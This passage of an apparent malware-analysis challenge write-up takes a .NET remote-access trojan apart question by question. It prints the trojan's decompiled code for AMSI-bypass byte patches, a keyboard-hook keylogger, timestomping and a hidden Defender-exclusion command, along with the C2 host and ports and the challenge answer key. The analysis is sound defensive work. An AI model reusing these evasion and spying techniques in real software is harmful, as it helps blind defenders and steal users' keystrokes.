I rebuilt the decryption offline in Python instead of running the sample: PBKDF2 with SHA-1, the salt <code style="color:chartreuse;">DcRatByqwqdanchun</code> and 50,000 iterations, deriving 96 bytes at once (the first 32 as the AES key, the last 64 as the HMAC key). The Base64 value splits into a 32-byte HMAC, a 16-byte IV, and the ciphertext. My first attempt failed its HMAC check and returned a padding error, because I had left the key as a placeholder. Once I used the decoded <code style="color:chartreuse;">Settings.Key</code>, the HMAC verified (<code style="color:chartreuse;">hmac ok: True</code>) and the plaintext came out.
</p>

<h2 style="color:crimson; font-family: 'Press Start 2P', 'system-ui'">Q15 — What is the full mutex created when the malware is running with administrator privileges?</h2>

<p>
<b style="color:cornflowerblue;">Answer:</b>
</p>

```
aa_Admin
```

<hr>

<p>
ETW was only half of the defender-blinding story. The RAT also targets AMSI, the interface that lets antivirus engines inspect scripts and in-memory code before they run. The class that does this sits in the <code style="color:chartreuse;">Client.Connection</code> namespace and is simply called <code style="color:chartreuse;">Amsi</code>. Its entry point is <code style="color:chartreuse;">Bypass()</code>:
</p>

```csharp
	public static void Bypass()
		{
			string text = "uFcA";
			text += "B4DD";
			string text2 = "uFcAB4";
			text2 += "DCGAA=";
			if (Amsi.is64Bit())
			{
				Amsi.PatchA(Convert.FromBase64String(text));
				return;
			}
			Amsi.PatchA(Convert.FromBase64String(text2));
		}
```

<img src="/assets/img/pyvenom_solve16.png" alt="Solve16" style="display:block; margin:20px auto; border-radius:12px; max-width:80%;">

<p style="text-align:center;">
<i>Figure 16: <code style="color:chartreuse;">Amsi.Bypass()</code> in dnSpy, with the two split Base64 strings highlighted.</i>
</p>

<p>
This is the same habit seen in the Python payload: each string is cut into two pieces and joined at run time, so searching the binary for the complete Base64 value finds nothing. Joining the pieces by hand gives <code style="color:chartreuse;">uFcA</code> + <code style="color:chartreuse;">B4DD</code> = <code style="color:chartreuse;">uFcAB4DD</code> and <code style="color:chartreuse;">uFcAB4</code> + <code style="color:chartreuse;">DCGAA=</code> = <code style="color:chartreuse;">uFcAB4DCGAA=</code>. The <code style="color:chartreuse;">is64Bit()</code> check picks which one is written: the first for 64-bit processes, the second for 32-bit.
</p>

<p>
The visible start of <code style="color:chartreuse;">PatchA</code> shows the next step: it decodes another Base64 string, <code style="color:chartreuse;">YW1zaS5kbGw=</code>, with <code style="color:chartreuse;">Encoding.Default.GetString</code>, which looks like a library name being hidden in the same way. I decoded it by hand as <code style="color:chartreuse;">amsi.dll</code> but did not confirm it with a tool, so I treat that as likely. I did not examine the rest of <code style="color:chartreuse;">PatchA</code>, so I cannot say here how the function resolves <code style="color:chartreuse;">AmsiScanBuffer</code> or writes the bytes.
</p>

<p>
To see what the patches do, I decoded both strings in Python and printed them as hex:
</p>

```python
import base64print(base64.b64decode("uFcAB4DD").hex())print(base64.b64decode("uFcAB4DCGAA=").hex())
```

<p>
The output was <code style="color:chartreuse;">b857000780c3</code> for the 64-bit string and <code style="color:chartreuse;">b857000780c21800</code> for the 32-bit one.
</p>

<img src="/assets/img/pyvenom_solve16_1.png" alt="Solve16_1" style="display:block; margin:20px auto; border-radius:12px; max-width:80%;">

<p>
Both start with <code style="color:chartreuse;">b8 57 00 07 80</code>, which is <code style="color:chartreuse;">mov eax, 0x80070057</code>, the error code <code style="color:chartreuse;">E_INVALIDARG</code>. The 64-bit version then ends with <code style="color:chartreuse;">c3</code> (<code style="color:chartreuse;">ret</code>), and the 32-bit version with <code style="color:chartreuse;">c2 18 00</code> (<code style="color:chartreuse;">ret 0x18</code>), a return that also cleans 24 bytes of arguments off the stack, matching the six arguments of <code style="color:chartreuse;">AmsiScanBuffer</code> under the 32-bit calling convention. I disassembled these by hand from the hex, so the exact meaning is my reading and not a disassembler's output.
</p>

<h2 style="color:crimson; font-family: 'Press Start 2P', 'system-ui'">Q16 — Which Base64 encoded strings are used to patch AmsiScanBuffer for the x64 and x86 architectures?</h2>

<p>
<b style="color:cornflowerblue;">Answer:</b>
</p>

```
uFcAB4DD, uFcAB4DCGAA=
```

<hr>

<p>
Once the RAT is connected to its server, everything it sends goes through one method: <code style="color:chartreuse;">ClientSocket.Send</code>, in the <code style="color:chartreuse;">Client.Connection</code> namespace. Reading it shows how the network protocol frames a message, because the first thing it writes is not the message itself but its length:
</p>

```csharp
byte[] bytes = BitConverter.GetBytes(msg.Length);
						ClientSocket.TcpClient.Poll(-1, SelectMode.SelectWrite);
						ClientSocket.SslClient.Write(bytes, 0, bytes.Length);
```

<img src="/assets/img/pyvenom_solve17.png" alt="Solve17" style="display:block; margin:20px auto; border-radius:12px; max-width:80%;">

<p style="text-align:center;">
<i>Figure 17: <code style="color:chartreuse;">ClientSocket.Send</code> in dnSpy, with the write of the length header highlighted (line 294).</i>
</p>

<p>
<code style="color:chartreuse;">msg</code> is a <code style="color:chartreuse;">byte[]</code>, so <code style="color:chartreuse;">msg.Length</code> is an <code style="color:chartreuse;">int</code>, and <code style="color:chartreuse;">BitConverter.GetBytes</code> on an <code style="color:chartreuse;">int</code> returns a 4-byte array. That array is written to <code style="color:chartreuse;">SslClient</code> first. The method then checks whether the message is larger than 1,000,000 bytes: if so, it copies it through a <code style="color:chartreuse;">MemoryStream</code> in chunks of 50,000 bytes, otherwise it writes it in one call. Either way, the receiver reads a 4-byte length first and then knows how many bytes to expect.
</p>

<p>
The stream the data is written to is <code style="color:chartreuse;">SslClient</code>, which is the TLS layer, so the encryption happens below this method. That explains the wording of the question: the length header is built in plain form, before anything reaches TLS.
</p>

<h2 style="color:crimson; font-family: 'Press Start 2P', 'system-ui'">Q17 — How many bytes are allocated for the packet length header before encryption?</h2>

<p>
<b style="color:cornflowerblue;">Answer:</b>
</p>

```
4
```

<hr>

<p>
Before looking at what the RAT says to its server, I wanted to know how it structures a message. The class that talks to the server, <code style="color:chartreuse;">ClientSocket</code>, is the natural place to check, and the answer is already in the first lines of the file, in its <code style="color:chartreuse;">using</code> directives:
</p>

```csharp
using System.Net.Security;
using System.Security.Authentication;
using System.Security.Cryptography.X509Certificates;
using Client.Helper;
using MessagePackLib.MessagePack;
```

<img src="/assets/img/pyvenom_solve18.png" alt="Solve18" style="display:block; margin:20px auto; border-radius:12px; max-width:80%;">

<p style="text-align:center;">
<i>Figure 18: The top of <code style="color:chartreuse;">ClientSocket</code> in dnSpy, with the <code style="color:chartreuse;">MessagePackLib.MessagePack</code> import highlighted (line 14).</i>
</p>

<p>
The <code style="color:chartreuse;">MessagePackLib.MessagePack</code> namespace is not a .NET Framework namespace. In the Assembly Explorer it appears as its own namespace inside the same assembly (with a helper class, <code style="color:chartreuse;">BytesTools</code>), which means the library is compiled into the RAT instead of being referenced from outside. The class also exposes a <code style="color:chartreuse;">Packs</code> list of <code style="color:chartreuse;">MsgPack</code> objects and a <code style="color:chartreuse;">Read(object)</code> method, so the incoming and outgoing messages are objects of that library, not plain strings.
</p>

<p>
The neighboring imports describe the transport: <code style="color:chartreuse;">System.Net.Security</code>, <code style="color:chartreuse;">System.Security.Authentication</code> and <code style="color:chartreuse;">X509Certificates</code> are the pieces .NET uses for TLS, which fits the <code style="color:chartreuse;">SslClient</code> field seen on the same class. That is a hint, not a proof: I did not open the method that sets the connection up.
</p>

<h2 style="color:crimson; font-family: 'Press Start 2P', 'system-ui'">Q18 — Which serialization framework is used to structure the messages sent by the RAT to the C2 server?</h2>

<p>
<b style="color:cornflowerblue;">Answer:</b>
</p>

```
MessagePack
```

<hr>

<p>
The serialized message is not sent as it is. Next to <code style="color:chartreuse;">MsgPack</code> in the <code style="color:chartreuse;">MessagePackLib.MessagePack</code> namespace sits a small class called <code style="color:chartreuse;">Zip</code>, with only two methods, <code style="color:chartreuse;">Compress</code> and <code style="color:chartreuse;">Decompress</code>. Its <code style="color:chartreuse;">Decompress</code> method is visible in full:
</p>

```csharp
public static byte[] Decompress(byte[] input)
		{
			byte[] result;
			using (MemoryStream memoryStream = new MemoryStream(input))
			{
				byte[] array = new byte[4];
				memoryStream.Read(array, 0, 4);
				int num = BitConverter.ToInt32(array, 0);
				using (GZipStream gzipStream = new GZipStream(memoryStream, CompressionMode.Decompress))
				{
					byte[] array2 = new byte[num];
					gzipStream.Read(array2, 0, num);
					result = array2;
				}
			}
			return result;
		}
```

<img src="/assets/img/pyvenom_solve19.png" alt="Solve19" style="display:block; margin:20px auto; border-radius:12px; max-width:80%;">

<p style="text-align:center;">
<i>Figure 19: The <code style="color:chartreuse;">Zip</code> class in dnSpy, with <code style="color:chartreuse;">GZipStream</code> highlighted (line 19) and the class listed beside <code style="color:chartreuse;">MsgPack</code> in the Assembly Explorer.</i>
</p>

<p>
Reading it from the top shows the format. The method first reads four bytes and converts them to an <code style="color:chartreuse;">int</code>: this is the original, uncompressed size. It then opens a <code style="color:chartreuse;">GZipStream</code> in decompression mode over the rest of the data and reads exactly that many bytes into a new array. So a compressed message is a 4-byte size followed by a GZip stream.
</p>

<p>
<code style="color:chartreuse;">Compress</code> is the mirror image. It does not appear in the figure, but the Assembly Explorer lists <code style="color:chartreuse;">Compress(byte[])</code> next to <code style="color:chartreuse;">Decompress(byte[])</code>, and from the shape of <code style="color:chartreuse;">Decompress</code> I expect it to write the original length first and then the GZip stream. I did not open its body in this screenshot.
</p>

<h2 style="color:crimson; font-family: 'Press Start 2P', 'system-ui'">Q19 — Which compression algorithm is applied to serialized messages before transmission?</h2>

<p>
<b style="color:cornflowerblue;">Answer:</b>
</p>

```
GZip
```

<hr>

<p>
After connecting, the RAT needs to introduce itself, and it does so in a method called <code style="color:chartreuse;">SendInfo</code> in the <code style="color:chartreuse;">IdSender</code> class (inside <code style="color:chartreuse;">Client.Helper</code>). It builds a MessagePack object and fills it with everything a server operator would want to know about the new machine:
</p>

```csharp
public static byte[] SendInfo()
		{
			MsgPack msgPack = new MsgPack();
			msgPack.ForcePathObject("Pac_ket").AsString = "ClientInfo";
			msgPack.ForcePathObject("HWID").AsString = Settings.Hw_id;
			msgPack.ForcePathObject("User").AsString = Environment.UserName.ToString();
			msgPack.ForcePathObject("OS").AsString = new ComputerInfo().OSFullName.ToString().Replace("Microsoft", null) + " " + Environment.Is64BitOperatingSystem.ToString().Replace("True", "64bit").Replace("False", "32bit");
			msgPack.ForcePathObject("Camera").AsString = Camera.havecamera().ToString();
			msgPack.ForcePathObject("Path").AsString = Process.GetCurrentProcess().MainModule.FileName;
			msgPack.ForcePathObject("Version").AsString = Settings.Ver_sion;
			msgPack.ForcePathObject("Admin").AsString = Methods.IsAdmin().ToString().ToLower().Replace("true", "Admin").Replace("false", "User");
			msgPack.ForcePathObject("Perfor_mance").AsString = Methods.GetActiveWindowTitle();
			msgPack.ForcePathObject("Paste_bin").AsString = Settings.Paste_bin;
			msgPack.ForcePathObject("Anti_virus").AsString = Methods.Antivirus();
			msgPack.ForcePathObject("Install_ed").AsString = IdSender.GetInstallTime();
			msgPack.ForcePathObject("Po_ng").AsString = "";
			msgPack.ForcePathObject("Group").AsString = Settings.Group;
			msgPack.ForcePathObject("Chat").AsString = IdSender.DetectChatApps();
			return msgPack.Encode2Bytes();
		}
```

<img src="/assets/img/pyvenom_solve20.png" alt="Solve20" style="display:block; margin:20px auto; border-radius:12px; max-width:80%;">

<p style="text-align:center;">
<i>Figure 20: <code style="color:chartreuse;">IdSender.SendInfo()</code> in dnSpy, with the packet identifier <code style="color:chartreuse;">ClientInfo</code> highlighted (line 88).</i>
</p>

<p>
The key line is the second one. Every message in this protocol carries a field that names its type, and here that field is <code style="color:chartreuse;">Pac_ket</code>, set to <code style="color:chartreuse;">ClientInfo</code>. The underscore is not a typo of mine: the RAT deliberately spells its field names with underscores (<code style="color:chartreuse;">Pac_ket</code>, <code style="color:chartreuse;">Ver_sion</code>, <code style="color:chartreuse;">Perfor_mance</code>, <code style="color:chartreuse;">Anti_virus</code>, <code style="color:chartreuse;">Install_ed</code>), which makes a plain search for <code style="color:chartreuse;">Packet</code> in the decompiled code return nothing useful. The rest of the method is a profile of the victim: a hardware ID, the logged-in user, the OS and its bitness, whether a camera exists, the path of the running executable, the RAT's version, whether it runs as admin, the title of the active window, an installed antivirus, and the install time. The visible lines end at <code style="color:chartreuse;">Install_ed</code>; the method continues below the screenshot, and the Python code I used earlier lists <code style="color:chartreuse;">Group</code> and a chat-application field as well.
</p>

<p>
The method returns <code style="color:chartreuse;">msgPack.Encode2Bytes()</code>, which is the byte array that <code style="color:chartreuse;">ClientSocket.Send</code> then frames and writes.
</p>

<h2 style="color:crimson; font-family: 'Press Start 2P', 'system-ui'">Q20 — Which specific packet identifier is sent by the RAT immediately following the successful establishment of the TLS session?</h2>

<p>
<b style="color:cornflowerblue;">Answer:</b>
</p>

```
ClientInfo
```

<hr>

<h3 style="color:crimson; font-family: 'Press Start 2P', 'system-ui'">The Command That Loads Code</h3>

<p>
Where <code style="color:chartreuse;">SendInfo</code> is the RAT talking, <code style="color:chartreuse;">ClientSocket.Read</code> is the RAT listening. Every message that arrives from the server is passed to this method, which decodes it and branches on the packet identifier:
</p>

```csharp
		public static void Read(object data)
		{
			try
			{
				MsgPack msgPack = new MsgPack();
				msgPack.DecodeFromBytes((byte[])data);
				string asString = msgPack.ForcePathObject("Pac_ket").AsString;
				if (!(asString == "Po_ng"))
				{
					if (!(asString == "plu_gin"))
					{
						if (!(asString == "save_Plugin"))
						{
							goto IL_1C7;
						}
					}
					else
					{
				----
```

<img src="/assets/img/pyvenom_solve21.png" alt="Solve21" style="display:block; margin:20px auto; border-radius:12px; max-width:80%;">

<p style="text-align:center;">
<i>Figure 21: The start of <code style="color:chartreuse;">ClientSocket.Read</code> in dnSpy, with the identifier <code style="color:chartreuse;">plu_gin</code> highlighted (line 367).</i>
</p>

<p>
The decompiler flattened the control flow into nested negations, which makes it harder to read than the original <code style="color:chartreuse;">switch</code>, but the structure is clear. The method decodes the incoming bytes as MessagePack, reads the <code style="color:chartreuse;">Pac_ket</code> field (the same obfuscated name seen in <code style="color:chartreuse;">SendInfo</code>), and compares it against three known values: <code style="color:chartreuse;">Po_ng</code>, <code style="color:chartreuse;">plu_gin</code> and <code style="color:chartreuse;">save_Plugin</code>. Anything else jumps to the end of the method (<code style="color:chartreuse;">IL_1C7</code>) and is ignored. For <code style="color:chartreuse;">plu_gin</code>, the code enters the <code style="color:chartreuse;">else</code> branch and immediately asks <code style="color:chartreuse;">SetRegistry.GetValue</code> about a field named <code style="color:chartreuse;">Dll</code>, which means this command carries a plugin identifier and the RAT checks whether it already has that plugin stored.
</p>

<p>
The visible lines stop there. What happens when the plugin is found, and when it is missing, is in the lines below the screenshot, and I analyze it in the next section.
</p>

<h2 style="color:crimson; font-family: 'Press Start 2P', 'system-ui'">Q21 — Which packet identifier is used by the C2 server to instruct the RAT to load and execute a plugin?</h2>

<p>
<b style="color:cornflowerblue;">Answer:</b>
</p>

```
plu_gin
```

<hr>

<p>
The previous section stopped at the line that asks the registry about a plugin. The next lines show what the RAT does with the answer, and they are what turns <code style="color:chartreuse;">plu_gin</code> into a full exchange with the server. Here is the middle of <code style="color:chartreuse;">ClientSocket.Read</code>:
</p>

```csharp

							if (SetRegistry.GetValue(msgPack.ForcePathObject("Dll").AsString) == null)
							{
								ClientSocket.Packs.Add(msgPack);
								MsgPack msgPack2 = new MsgPack();
								msgPack2.ForcePathObject("Pac_ket").SetAsString("sendPlugin");
								msgPack2.ForcePathObject("Hashes").SetAsString(msgPack.ForcePathObject("Dll").AsString);
								ClientSocket.Send(msgPack2.Encode2Bytes());
							}
							else
```

<img src="/assets/img/pyvenom_solve22.png" alt="Solve22" style="display:block; margin:20px auto; border-radius:12px; max-width:80%;">

<p style="text-align:center;">
<i>Figure 22: The missing-plugin branch of <code style="color:chartreuse;">ClientSocket.Read</code>, with <code style="color:chartreuse;">sendPlugin</code> highlighted (line 382).</i>
</p>

<p>
When the server sends <code style="color:chartreuse;">plu_gin</code> with a <code style="color:chartreuse;">Dll</code> value, the RAT looks that value up with <code style="color:chartreuse;">SetRegistry.GetValue</code>. If the lookup returns <code style="color:chartreuse;">null</code>, the plugin is not stored on this machine yet, and the RAT does three things: it keeps the original request in a list called <code style="color:chartreuse;">Packs</code>, it builds a new message whose <code style="color:chartreuse;">Pac_ket</code> is <code style="color:chartreuse;">sendPlugin</code> and whose <code style="color:chartreuse;">Hashes</code> field repeats the <code style="color:chartreuse;">Dll</code> value it was asked for, and it sends that message back to the server with <code style="color:chartreuse;">ClientSocket.Send</code>. In other words, the RAT does not carry the plugin: it asks for it by identifier, and holds on to the pending request until the code arrives.
</p>

<p>
The screenshot ends at the <code style="color:chartreuse;">else</code>, which is the branch where the plugin is already known. From the code I pasted earlier, that branch calls <code style="color:chartreuse;">ClientSocket.Invoke(msgPack)</code> and a separate <code style="color:chartreuse;">save_Plugin</code> packet is how the server delivers the missing code: the RAT stores it with <code style="color:chartreuse;">SetRegistry.SetValue</code> and then runs the requests waiting in <code style="color:chartreuse;">Packs</code>.  I did not capture those lines, so the rest of this paragraph is my reading of code outside this screenshot.
</p>

<p>
The exchange, as far as the visible code and my reading of the rest show, is:
</p>

```
C2  -> RAT : plu_gin     (Dll = plugin identifier)
RAT -> C2  : sendPlugin  (Hashes = same identifier)     [if not stored]
C2  -> RAT : save_Plugin (Hash + Dll bytes)             [not captured]
RAT        : runs the pending request via Invoke        [not captured]
```

<h2 style="color:crimson; font-family: 'Press Start 2P', 'system-ui'">Q22 — Which packet identifier is sent by the RAT if the requested plugin is not found in the registry?</h2>

<p>
<b style="color:cornflowerblue;">Answer:</b>
</p>

```
sendPlugin
```

<hr>

<p>
The RAT does not only wait for commands. A class in <code style="color:chartreuse;">Client.Helper</code> called <code style="color:chartreuse;">OfflineKeylogger</code> records keystrokes on its own, and the name suggests why: it logs locally, so the data is there even when the server cannot be reached. The Assembly Explorer shows what the class is made of, and the list reads like a keylogger's parts: <code style="color:chartreuse;">WH_KEYBOARD_LL</code> and <code style="color:chartreuse;">WM_KEYDOWN</code> (constants for a low-level keyboard hook), <code style="color:chartreuse;">SetWindowsHookEx</code>, <code style="color:chartreuse;">UnhookWindowsHookEx</code>, <code style="color:chartreuse;">CallNextHookEx</code>, a <code style="color:chartreuse;">LowLevelKeyboardProc</code>, <code style="color:chartreuse;">GetKeyboardState</code>, <code style="color:chartreuse;">GetKeyChar</code>, and window-related helpers such as <code style="color:chartreuse;">GetForegroundWindowTitle</code>.
</p>

<p>
Its entry point, <code style="color:chartreuse;">StartAsync</code>, decides where the logs go and starts the hook:
</p>

```csharp
public static void StartAsync()
		{
			OfflineKeylogger._logDir = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData), "Temp", "klogs");
			try
			{
				Directory.CreateDirectory(OfflineKeylogger._logDir);
			}
			catch
			{
			}
			Thread thread = new Thread(delegate()
			{
				OfflineKeylogger._hookID = OfflineKeylogger.SetHook(OfflineKeylogger._proc);
				Application.Run();
			});
			thread.IsBackground = true;
			thread.SetApartmentState(ApartmentState.STA);
			thread.Start();
		}
```

<img src="/assets/img/pyvenom_solve23.png" alt="Solve23" style="display:block; margin:20px auto; border-radius:12px; max-width:80%;">

<p style="text-align:center;">
<i>Figure 23: <code style="color:chartreuse;">OfflineKeylogger.StartAsync</code> in dnSpy, with the class listed in <code style="color:chartreuse;">Client.Helper</code>.</i>
</p>

<p>
The first statement builds the folder: the <code style="color:chartreuse;">LocalApplicationData</code> special folder, then <code style="color:chartreuse;">Temp</code>, then <code style="color:chartreuse;">klogs</code>. On Windows that special folder is <code style="color:chartreuse;">%LOCALAPPDATA%</code>, so the directory is <code style="color:chartreuse;">%LOCALAPPDATA%\Temp\klogs</code>. The code creates it inside a <code style="color:chartreuse;">try</code>/<code style="color:chartreuse;">catch</code> that swallows errors, so a failure stays silent. It then starts a background thread that installs the keyboard hook through <code style="color:chartreuse;">SetHook</code> and calls <code style="color:chartreuse;">Application.Run()</code> to keep a message loop alive; the thread is set to single-threaded apartment state, which a hook needs in order to receive messages. Because the thread is a background thread, it does not keep the process alive by itself.
</p>

<p>
The file name comes from a second method, <code style="color:chartreuse;">GetLogFile</code>, which is listed in the Explorer but not open in this screenshot. From the code I read earlier, it builds the name from the current date in <code style="color:chartreuse;">yyyy-MM-dd</code> format plus <code style="color:chartreuse;">.txt</code>, and combines it with the log folder.
</p>

<img src="/assets/img/pyvenom_solve23_2.png" alt="Solve23_2" style="display:block; margin:20px auto; border-radius:12px; max-width:80%;">

<p>
Together with the folder above, that gives one file per day.
</p>

<h2 style="color:crimson; font-family: 'Press Start 2P', 'system-ui'">Q23 — What is the full path and naming convention used by the RAT for its keylogger log files?</h2>

<p>
<b style="color:cornflowerblue;">Answer:</b>
</p>

```
%LOCALAPPDATA%\Temp\klogs\yyyy-MM-dd.txt
```

<hr>

<p>
After installing itself, the RAT does something that has nothing to do with running and everything to do with not being noticed: it changes the dates on its own file. The code is in <code style="color:chartreuse;">Client.Install.NormalStartup</code>, inside the method <code style="color:chartreuse;">Install()</code>:
</p>

```csharp
try
				{
					DateTime dateTime = new DateTime(2022, 3, 15, 10, 30, 0);
					File.SetCreationTime(fileName, dateTime);
					File.SetLastWriteTime(fileName, dateTime);
					File.SetLastAccessTime(fileName, dateTime);
				}
```

<img src="/assets/img/pyvenom_solve24.png" alt="Solve24" style="display:block; margin:20px auto; border-radius:12px; max-width:80%;">

<p style="text-align:center;">
<i>Figure 24: The timestomping block in <code style="color:chartreuse;">NormalStartup.Install()</code>, highlighted (lines 31 to 36).</i>
</p>

<p>
This technique is called timestomping. The author builds one <code style="color:chartreuse;">DateTime</code> with fixed values, year 2022, month 3, day 15, hour 10, minute 30, second 0, and applies it to all three timestamps a file has: creation time, last write time and last access time. After that, a directory listing or a timeline sorted by date would place the malware in March 2022, months or years before the infection, and among older, legitimate files. The whole block sits inside a <code style="color:chartreuse;">try</code>/<code style="color:chartreuse;">catch</code> that does nothing on failure, so if the change cannot be made the RAT carries on silently.
</p>

<p>
The target is the variable <code style="color:chartreuse;">fileName</code>. Its definition is above this part of the method, and I did not capture it in this screenshot, so I cannot say from the figure alone which file it names; the question describes it as the malware binary.
</p>

<p>
The lines just above the block are worth noting. They build a command that ends with <code style="color:chartreuse;">Add-MpPreference -ExclusionProcess '</code> followed by the file name without its extension and <code style="color:chartreuse;">.exe'</code>, and they start it with <code style="color:chartreuse;">WindowStyle = ProcessWindowStyle.Hidden</code> and <code style="color:chartreuse;">CreateNoWindow = true</code>. <code style="color:chartreuse;">Add-MpPreference</code> is the PowerShell cmdlet that adds an exclusion to Microsoft Defender, so, as far as the visible fragment shows, the RAT hides a Defender exclusion for its own process in the same method that falsifies its dates. I only see the end of that statement, so I do not know which executable it starts or the rest of its arguments.
</p>

<h2 style="color:crimson; font-family: 'Press Start 2P', 'system-ui'">Q24 — What is the exact date and time used for timestomping the malware binary?</h2>

<p>
<b style="color:cornflowerblue;">Answer:</b>
</p>

```
2022-03-15 10:30:00
```

<hr>

<p>
The last question asks where the RAT connects. I expected the answer in the <code style="color:chartreuse;">Settings</code> class, and the fields are there, but they hold no readable address. The three that matter, <code style="color:chartreuse;">Hos_ts</code>, <code style="color:chartreuse;">Por_ts</code> and <code style="color:chartreuse;">Paste_bin</code>, are Base64 strings of the same shape as the mutex name from earlier: 88 characters each, decoding to 64 bytes, with nothing readable inside.
</p>

<img src="/assets/img/pyvenom_solve25_1.png" alt="Solve25_1" style="display:block; margin:20px auto; border-radius:12px; max-width:80%;">

<p style="text-align:center;">
<i>Figure 25: The three encrypted fields in the <code style="color:chartreuse;">Settings</code> class.</i>
</p>

<p>
Before decrypting them, I read the method that uses them, <code style="color:chartreuse;">ClientSocket.InitializeClient</code>. It starts with a branch on <code style="color:chartreuse;">Paste_bin</code>:
</p>

```csharp
if (Settings.Paste_bin == "null")
{
    string text = Settings.Hos_ts.Split(',')[new Random().Next(Settings.Hos_ts.Split(',').Length)];
    int port = Convert.ToInt32(Settings.Por_ts.Split(',')[new Random().Next(Settings.Por_ts.Split(',').Length)]);
    ...
}
else
{
    using (WebClient webClient = new WebClient())
    {
        string[] array = webClient.DownloadString(Settings.Paste_bin).Split(':');
        Settings.Hos_ts = array[0];
        Settings.Por_ts = array[new Random().Next(1, array.Length)];
    }
}
```

<p>
There are two ways to learn the server. If <code style="color:chartreuse;">Paste_bin</code> is the string <code style="color:chartreuse;">"null"</code>, the RAT uses the embedded lists: it splits <code style="color:chartreuse;">Hos_ts</code> and <code style="color:chartreuse;">Por_ts</code> on commas and picks one host and one port at random, so the configuration can hold several of each. Otherwise it downloads the text at the <code style="color:chartreuse;">Paste_bin</code> address and takes the host and ports from it, separated by colons. That second path would let an operator change the server without rebuilding the sample. Which path this sample takes depends on what <code style="color:chartreuse;">Paste_bin</code> contains once decrypted.
</p>

<p>
To read the fields I reused the method from the mutex section, in a short offline script that only decodes data: PBKDF2 with SHA-1, the salt <code style="color:chartreuse;">DcRatByqwqdanchun</code>, 50,000 iterations, and 96 derived bytes split into an AES key (32) and an HMAC key (64). It checks the HMAC before decrypting.
</p>

```python
master = base64.b64decode(KEY_B64).decode()
km = hashlib.pbkdf2_hmac("sha1", master.encode(), SALT, 50000, dklen=96)
key, auth = km[:32], km[32:]

for name, b64 in FIELDS.items():
    blob = base64.b64decode(b64)
    tag, iv, ct = blob[:32], blob[32:48], blob[48:]
    ok = hmac.compare_digest(tag, hmac.new(auth, iv + ct, hashlib.sha256).digest())
    plain = unpad(AES.new(key, AES.MODE_CBC, iv).decrypt(ct), 16).decode() if ok else None
    print(f"{name:<10} {ok}  {plain}")
```

<p>
The output:
</p>

```
Hos_ts     True  yoindje.shop
Por_ts     True  12159,8848
Paste_bin  True  null
```

<img src="/assets/img/pyvenom_solve25_2.png" alt="Solve25_2" style="display:block; margin:20px auto; border-radius:12px; max-width:80%;">

<p style="text-align:center;">
<i>Figure 27: The decryption script and its output. All three HMAC checks pass.</i>
</p>

<p>
<code style="color:chartreuse;">True</code> on all three lines means each blob authenticated with the derived key, so these are the real plaintexts and not a lucky decode. <code style="color:chartreuse;">Paste_bin</code> is <code style="color:chartreuse;">null</code>, so this sample uses the embedded configuration: the host is <code style="color:chartreuse;">yoindje.shop</code>, and the RAT picks one of two ports, <code style="color:chartreuse;">12159</code> or <code style="color:chartreuse;">8848</code>. I only decrypted the values and read the code. I did not resolve the domain or connect to it, and I do not know whether the server is still alive.
</p>

<h2 style="color:crimson; font-family: 'Press Start 2P', 'system-ui'">Q25 — What is the C2 domain and the ports used by the RAT for communication?</h2>

<p>
<b style="color:cornflowerblue;">Answer:</b>
</p>

```
yoindje.shop, 12159, 8848
```

<hr>

<p>
Thank you so much for taking the time to read this write-up. I hope it was helpful and easy to follow, and that you enjoyed the journey of digging through this malware, layer by layer, until we tracked down its C2 server.
</p>

<p>
If I made any mistakes along the way, they are my own (or from Shaytan). Any good or correct part of this write-up is purely from Allah.
</p>

<p>
One last request: if you benefited from this write-up, please take a moment to make dua for my mother, and ask Allah to have mercy on her.
</p>

<p>
اللهم ارحم أمي واغفر لها، وأكرم نزلها، ووسّع مدخلهاوأدخلها فسيح جناتك يا الله.
</p>

<p>
Thanks for reading, and may Allah reward you.
</p>


</div>
